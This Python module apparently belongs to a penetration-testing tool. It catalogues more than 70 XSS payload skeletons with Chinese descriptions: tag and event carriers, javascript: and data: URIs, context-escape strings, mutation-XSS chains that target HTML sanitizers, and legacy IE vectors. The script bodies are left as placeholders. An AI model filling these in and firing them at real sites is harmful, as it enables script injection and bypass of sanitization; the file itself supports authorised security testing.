"""Payload template and skeleton presets (70+ entries)."""

from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class PayloadTemplate:
    id: str
    name: str
    category: str
    category_label: str
    skeleton: str
    note: str
    kind: str = "basic"
    context_scope: tuple[str, ...] = ()
    browser_scope: tuple[str, ...] = ()
    legacy_only: bool = False

    def searchable_text(self) -> str:
        return " ".join(
            (
                self.id,
                self.name,
                self.category,
                self.category_label,
                self.skeleton,
                self.note,
                self.kind,
            )
        )


CATEGORY_LABELS: dict[str, str] = {
    "basic_probe": "基础探测",
    "tag_carrier": "标签载体",
    "attribute_event": "属性与事件",
    "protocol": "协议载体",
    "context_escape": "上下文逃逸",
    "param": "参数形态",
    "mxss": "mXSS 骨架",
}

CATEGORY_ORDER: tuple[str, ...] = tuple(CATEGORY_LABELS)

HTML_SCOPE = (
    "html_text",
    "html_attr_double",
    "html_attr_single",
    "html_attr_unquoted",
    "svg",
    "xml",
    "dom_sink",
    "event_handler_attr",
    "iframe_srcdoc",
    "markdown",
)
ATTR_SCOPE = (
    "html_text",
    "html_attr_double",
    "html_attr_single",
    "html_attr_unquoted",
    "svg",
    "xml",
    "dom_sink",
    "event_handler_attr",
    "iframe_srcdoc",
)
MODERN_BROWSERS = ("chrome", "firefox", "safari", "edge")


def _template(
    id: str,
    name: str,
    category: str,
    skeleton: str,
    note: str = "",
    *,
    kind: str = "basic",
    contexts: tuple[str, ...] = (),
    browsers: tuple[str, ...] = (),
    legacy: bool = False,
) -> PayloadTemplate:
    return PayloadTemplate(
        id=id,
        name=name,
        category=category,
        category_label=CATEGORY_LABELS[category],
        skeleton=skeleton,
        note=note or "仅保存语法骨架与占位符；{JSCode}/{HTML}/{B64} 等由使用者在授权环境中自行替换。",
        kind=kind,
        context_scope=contexts,
        browser_scope=browsers,
        legacy_only=legacy,
    )


def load_templates() -> list[PayloadTemplate]:
    items: list[PayloadTemplate] = []

    # -- basic probes ----------------------------------------------------
    items += [
        _template("basic_tag_probe", "通用标签探测", "basic_probe", "<{TAG}>{MARKER}</{TAG}>", "确认当前点是否解析标签；{TAG}/{MARKER} 由用户替换。", kind="tag", contexts=HTML_SCOPE),
        _template("basic_attr_double", "双引号属性探针", "basic_probe", '">{MARKER}', "确认双引号属性是否可闭合；{MARKER} 由用户替换。", kind="attribute", contexts=("html_attr_double",)),
        _template("basic_attr_single", "单引号属性探针", "basic_probe", "'>{MARKER}", "确认单引号属性是否可闭合。", kind="attribute", contexts=("html_attr_single",)),
        _template("basic_attr_event", "属性后事件探针", "basic_probe", '{MARKER}" onmouseover="{JSCode}', "先闭合属性再追加事件属性骨架（需要用户交互）。", kind="attribute", contexts=HTML_SCOPE),
        _template("basic_js_single", "JS 单引号字符串探针", "basic_probe", "';{JSCode}//", "闭合单引号字符串并注释行尾。", kind="attribute", contexts=("js_string_single",)),
        _template("basic_js_double", "JS 双引号字符串探针", "basic_probe", '";{JSCode}//', "闭合双引号字符串并注释行尾。", kind="attribute", contexts=("js_string_double",)),
        _template("basic_template_literal", "模板字面量探针", "basic_probe", "${MARKER}", "确认模板字面量是否支持插值。", kind="attribute", contexts=("js_template_literal",)),
    ]

    # -- tag carriers ----------------------------------------------------
    tag_rows = [
        ("tpl_script", "script 标签", "<script>{JSCode}</script>", "基础 script 载体；现代浏览器对动态 innerHTML 不执行。", "all"),
        ("tpl_img_onerror", "img onerror 事件", "<img src=x onerror={JSCode}>", "资源错误事件载体；CSP/清洗器可阻断。", "all"),
        ("tpl_svg_onload", "svg onload 事件", "<svg onload={JSCode}>", "SVG 命名空间自动事件载体。", "all"),
        ("tpl_svg_script", "svg 内 script", "<svg><script>{JSCode}</script></svg>", "SVG 脚本元素，受命名空间与清洗器影响。", "all"),
        ("tpl_body_onload", "body onload 事件", "<body onload={JSCode}>", "顶层文档事件载体；插入已有 body 内不一定触发。", "all"),
        ("tpl_details_ontoggle", "details ontoggle 事件", "<details open ontoggle={JSCode}>", "解析时 open 触发 toggle 的免交互候选。", "all"),
        ("tpl_marquee_onstart", "marquee onstart 事件", "<marquee onstart={JSCode}>", "历史元素事件载体，仅作兼容对照。", "all"),
        ("tpl_video_source", "video/source onerror", "<video><source onerror={JSCode}></video>", "媒体加载失败事件载体。", "all"),
        ("tpl_input_autofocus", "input autofocus", "<input autofocus onfocus={JSCode}>", "自动聚焦事件载体；焦点策略影响触发。", "all"),
        ("tpl_button_autofocus", "button autofocus", "<button autofocus onfocus={JSCode}>", "同上，button 变体。", "all"),
        ("tpl_select_autofocus", "select autofocus", "<select autofocus onfocus={JSCode}>", "同上，select 变体。", "all"),
        ("tpl_textarea_autofocus", "textarea autofocus", "<textarea autofocus onfocus={JSCode}></textarea>", "同上，textarea 变体。", "all"),
        ("tpl_iframe_srcdoc", "iframe srcdoc", '<iframe srcdoc="{HTML}"></iframe>', "嵌套 HTML 文档；sandbox 无 allow-scripts 不执行，继承父 CSP。", "modern"),
        ("tpl_object_data", "object data", '<object data="{PROTO}{JSCode}"></object>', "对象协议载体；{PROTO} 由用户选择/替换。", "all"),
        ("tpl_embed_src", "embed src", '<embed src="{PROTO}{JSCode}">', "嵌入协议载体；{PROTO} 由用户选择/替换。", "all"),
        ("tpl_form_action", "form action", '<form action="{PROTO}{JSCode}"><input type=submit>', "表单协议载体，需要提交。", "all"),
        ("tpl_meta_refresh", "meta refresh", '<meta http-equiv=refresh content="0;url={PROTO}{JSCode}">', "顶层导航载体；现代浏览器可能限制 javascript:/data:。", "modern"),
        ("tpl_base_href", "base href", '<base href="{PROTO}{JSCode}//">', "影响相对 URL 解析；{PROTO} 由用户替换。", "all"),
        ("tpl_link_stylesheet", "link stylesheet", '<link rel=stylesheet href="{PROTO}{JSCode}">', "历史样式表载体；现代浏览器通常不执行 javascript: URL。", "all"),
        ("tpl_style_import", "style @import", "<style>@import '{PROTO}{JSCode}';</style>", "CSS 解析差异载体；现代浏览器通常不执行。", "all"),
        ("tpl_template", "template 标签", "<template><script>{JSCode}</script></template>", "惰性内容，通常需要二次解析/序列化。", "all"),
        ("tpl_math_script", "MathML 内 script", "<math><mtext><script>{JSCode}</script></mtext></math>", "MathML 整合点/外来内容前置。", "all"),
    ]
    for tid, name, skeleton, note, browsers in tag_rows:
        scope = MODERN_BROWSERS if browsers == "modern" else ()
        items.append(_template(tid, name, "tag_carrier", skeleton, note, kind="tag", contexts=HTML_SCOPE, browsers=scope))

    # -- attribute and event -------------------------------------------------
    attr_rows = [
        ("tpl_event_bare", "事件属性（裸值）", "{EVENT}={JSCode}", "事件名与 JS 值由用户替换；无引号属性不能含空白。"),
        ("tpl_event_single", "事件属性（单引号）", "{EVENT}='{JSCode}'", "事件属性单引号骨架。"),
        ("tpl_event_double", "事件属性（双引号）", '{EVENT}="{JSCode}"', "事件属性双引号骨架。"),
        ("tpl_attr_proto_bare", "属性协议（裸值）", "{ATTR}={PROTO}{JSCode}", "普通属性协议载体骨架。"),
        ("tpl_attr_proto_single", "属性协议（单引号）", "{ATTR}='{PROTO}{JSCode}'", "属性协议单引号骨架。"),
        ("tpl_attr_proto_double", "属性协议（双引号）", '{ATTR}="{PROTO}{JSCode}"', "属性协议双引号骨架；Tab 依次定位 {ATTR}、{PROTO}、{JSCode}。"),
    ]
    for tid, name, skeleton, note in attr_rows:
        items.append(_template(tid, name, "attribute_event", skeleton, note, kind="attribute", contexts=ATTR_SCOPE))

    # -- protocol carriers ---------------------------------------------------
    protocol_rows = [
        ("tpl_proto_javascript", "javascript: 协议", "javascript:{JSCode}", "通用 JS 协议骨架。"),
        ("tpl_proto_javascript_ws", "javascript: 空白变体", "java\tscript:{JSCode}", "历史 URL 解析差异；Tab/换行/实体形式由用户替换。"),
        ("tpl_proto_data_html", "data:text/html", "data:text/html,{HTML}", "按 HTML 解析的 data URI。"),
        ("tpl_proto_data_html_b64", "data:text/html;base64", "data:text/html;base64,{B64}", "Base64 data URI 骨架，{B64} 由用户替换。"),
        ("tpl_proto_data_svg", "data:image/svg+xml", "data:image/svg+xml,{SVG}", "SVG data URI 骨架，{SVG} 由用户替换。"),
        ("tpl_proto_data_svg_b64", "data:image/svg+xml;base64", "data:image/svg+xml;base64,{B64}", "Base64 SVG data URI 骨架。"),
    ]
    for tid, name, skeleton, note in protocol_rows:
        items.append(_template(tid, name, "protocol", skeleton, note, kind="protocol"))

    # -- context-specific escape skeletons -----------------------------------
    context_rows = [
        ("ctx_html_text", "HTML 文本逃逸", "<{TAG}>{MARKER}</{TAG}>", "html_text"),
        ("ctx_html_attr_double", "HTML 属性（双引号）逃逸", '">{MARKER}', "html_attr_double"),
        ("ctx_html_attr_single", "HTML 属性（单引号）逃逸", "'>{MARKER}", "html_attr_single"),
        ("ctx_html_attr_unquoted", "HTML 属性（无引号）逃逸", " {ATTR}={MARKER}", "html_attr_unquoted"),
        ("ctx_js_single", "JS 字符串（单引号）逃逸", "';{JSCode}//", "js_string_single"),
        ("ctx_js_double", "JS 字符串（双引号）逃逸", '";{JSCode}//', "js_string_double"),
        ("ctx_js_template", "JS 模板字面量逃逸", "${MARKER}", "js_template_literal"),
        ("ctx_url_attr", "URL 属性逃逸", "javascript:{JSCode}", "url_attribute"),
        ("ctx_css", "CSS 值逃逸", 'background-image:url("{MARKER}")', "css_value"),
        ("ctx_json", "JSON 值逃逸", '"{MARKER}"', "json_value"),
        ("ctx_xml", "XML 逃逸", "<{TAG}>{MARKER}</{TAG}>", "xml"),
        ("ctx_markdown", "Markdown 链接逃逸", "[{MARKER}](javascript:{JSCode})", "markdown"),
        ("ctx_svg", "SVG 命名空间逃逸", '<svg onload="{JSCode}">', "svg"),
        ("ctx_dom_sink", "DOM sink 逃逸", 'innerHTML = "{MARKER}"', "dom_sink"),
        ("ctx_event", "事件处理器属性逃逸", 'onmouseover="{JSCode}"', "event_handler_attr"),
        ("ctx_srcdoc", "iframe srcdoc 逃逸", '<iframe srcdoc="{HTML}"></iframe>', "iframe_srcdoc"),
    ]
    for tid, name, skeleton, context_id in context_rows:
        browsers = MODERN_BROWSERS if context_id == "iframe_srcdoc" else ()
        items.append(
            _template(
                tid,
                name,
                "context_escape",
                skeleton,
                "仅替换语法骨架；占位符由使用者在授权环境中自行替换。",
                kind="context",
                contexts=(context_id,),
                browsers=browsers,
            )
        )

    # -- parameter shapes -----------------------------------------------------
    param_rows = [
        ("tpl_param_query", "查询参数（首个）", "?{PARAM}={PAYLOAD}", "URL 查询参数形态；{PAYLOAD} 为已构造的变体。"),
        ("tpl_param_append", "查询参数（追加）", "&{PARAM}={PAYLOAD}", "追加 URL 参数形态。"),
        ("tpl_param_json", "JSON body", '{"{PARAM}":"{PAYLOAD}"}', "JSON 请求体形态；注意转义。"),
        ("tpl_param_form", "表单形态", "{PARAM}={PAYLOAD}", "application/x-www-form-urlencoded 形态。"),
        ("tpl_param_header", "Header 形态", "X-Forwarded-For: {PAYLOAD}", "请求头占位形态；{PAYLOAD} 由用户替换。"),
    ]
    for tid, name, skeleton, note in param_rows:
        items.append(_template(tid, name, "param", skeleton, note, kind="param"))

    # -- mXSS skeletons (sanitized, placeholders intact) -----------------------
    mxss_rows = [
        ("mxss_tpl_form_math", "form/math/mglyph 链", '<form><math><mtext></form><form><mglyph><style></math><img src onerror={JSCode}>', "需 innerHTML/旧版 DOMPurify 等解析-序列化链。"),
        ("mxss_tpl_noscript", "noscript 闭合差异", '<noscript><p title="</noscript><img src=x onerror={JSCode}>">', "依赖脚本启用/禁用与二次解析。"),
        ("mxss_tpl_style", "style 闭合差异", '<style><a title="</style><img src=x onerror={JSCode}>">', "依赖清洗器先序列化再解析。"),
        ("mxss_tpl_math_table", "math/mtable/mglyph 链", '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror={JSCode}&gt;">', "依赖解析器/版本与 innerHTML 赋值。"),
        ("mxss_tpl_svg_p_style", "svg/p/style 链", '<svg></p><style><a id="</style><img src=1 onerror={JSCode}>">', "依赖解析器/版本与清洗器。"),
        ("mxss_tpl_math_option", "math/option/mglyph 链", '<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><style><a title="</style><img src=\'#\' onerror=\'{JSCode}\'>">', "依赖解析器/版本与双引号/单引号上下文。"),
        ("mxss_tpl_comment", "注释内标签", "<!--<img src=x onerror={JSCode}>-->", "通常不执行；需异常去注释/序列化顺序。"),
        ("mxss_tpl_cdata", "CDATA 差异", "<![CDATA[<img src=x onerror={JSCode}>]]>", "HTML 与 XML/SVG 的 CDATA 解析不同。"),
        ("mxss_tpl_noscript_raw", "noscript 原始文本", '<noscript><p title="</noscript><img src=x onerror={JSCode}>">', "与 noscript_tpl 相同结构的教学重复；按解析器版本验证。"),
        ("mxss_tpl_template", "template 惰性内容", "<template><script>{JSCode}</script></template>", "需要二次解析/序列化。"),
        ("mxss_tpl_foreignobject", "SVG foreignObject", "<svg><foreignObject><img src=x onerror={JSCode}></foreignObject></svg>", "外来内容内重新进入 HTML 解析。"),
        ("mxss_tpl_table", "table 内 script", "<table><svg><script>{JSCode}</script></svg></table>", "table foster parenting 与命名空间切换。"),
    ]
    for tid, name, skeleton, note in mxss_rows:
        items.append(
            _template(
                tid,
                name,
                "mxss",
                skeleton,
                note + " 仅脱敏骨架与占位符；可达性依赖具体解析器和版本。",
                kind="mxss",
                contexts=("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc", "svg"),
                browsers=MODERN_BROWSERS,
            )
        )

    # -- legacy carriers (IE profile only) ------------------------------------
    items += [
        _template(
            "tpl_legacy_isindex",
            "isindex（旧 IE）",
            "tag_carrier",
            '<isindex action="{PROTO}{JSCode}">',
            "仅旧 IE/Trident 历史知识提示；现代浏览器不解析。",
            kind="tag",
            contexts=HTML_SCOPE,
            browsers=("ie",),
            legacy=True,
        ),
        _template(
            "tpl_legacy_xml",
            "xml onload（旧 IE）",
            "tag_carrier",
            '<xml onload="{JSCode}">',
            "历史 XML 数据岛/行为知识；现代浏览器无此语义。",
            kind="tag",
            contexts=HTML_SCOPE,
            browsers=("ie",),
            legacy=True,
        ),
    ]

    return items


__all__ = [
    "PayloadTemplate",
    "CATEGORY_LABELS",
    "CATEGORY_ORDER",
    "load_templates",
]
